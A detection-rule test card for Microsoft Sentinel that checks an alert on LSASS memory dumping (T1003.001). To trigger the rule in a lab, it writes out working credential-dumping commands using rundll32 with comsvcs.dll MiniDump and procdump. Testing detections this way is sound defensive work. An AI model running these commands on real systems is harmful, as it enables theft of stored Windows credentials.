# Test Card: LSASS Memory Dump Attempt Detected

**Rule:** credential-access-lsass-dump.yaml
**MITRE ATT&CK:** T1003.001 - OS Credential Dumping: LSASS Memory
**Severity:** High

## Objective

Validate that the rule detects common LSASS credential dumping techniques via process creation command-line arguments.

## Prerequisites

- Windows endpoint with Azure Monitor Agent reporting to Sentinel
- Local administrator privileges on the test endpoint
- Process creation auditing enabled (Event ID 4688 with command-line logging)
- Atomic Red Team installed (optional)

## Test Steps

**Option A: Atomic Red Team**

```powershell
# T1003.001 - Test 1: Dump LSASS with procdump
Invoke-AtomicTest T1003.001 -TestNumbers 1

# T1003.001 - Test 2: Dump LSASS with comsvcs.dll
Invoke-AtomicTest T1003.001 -TestNumbers 2
```

**Option B: Manual Steps**

1. Open an elevated PowerShell prompt on the test endpoint.

2. Run the comsvcs.dll MiniDump technique:
   ```cmd
   rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump (Get-Process lsass).Id C:\Temp\lsass.dmp full
   ```

3. Alternatively, use procdump (download from Sysinternals):
   ```cmd
   procdump.exe -ma lsass.exe C:\Temp\lsass.dmp
   ```

**Note:** These commands require local administrator privileges and will be blocked by Credential Guard if enabled. Run them in a lab VM without Credential Guard for testing.

## Expected Result

- An alert fires within 1 hour with:
  - The hostname of the target machine
  - The account that ran the command
  - The full command line containing the LSASS dump indicator
  - The process name (rundll32.exe, procdump.exe, etc.)

## Verification in Sentinel

1. Navigate to **Microsoft Sentinel > Incidents**.
2. Look for an incident containing "LSASS" in the title.
3. Open the incident and verify:
   - The Host entity maps to the test endpoint.
   - The Account entity maps to the administrator account used.
   - The command line in custom details contains the dump command.
4. Confirm the Process entity is present in the investigation graph.

## Cleanup

```powershell
Remove-Item C:\Temp\lsass.dmp -ErrorAction SilentlyContinue

# If using Atomic Red Team
Invoke-AtomicTest T1003.001 -TestNumbers 1 -Cleanup
Invoke-AtomicTest T1003.001 -TestNumbers 2 -Cleanup
```
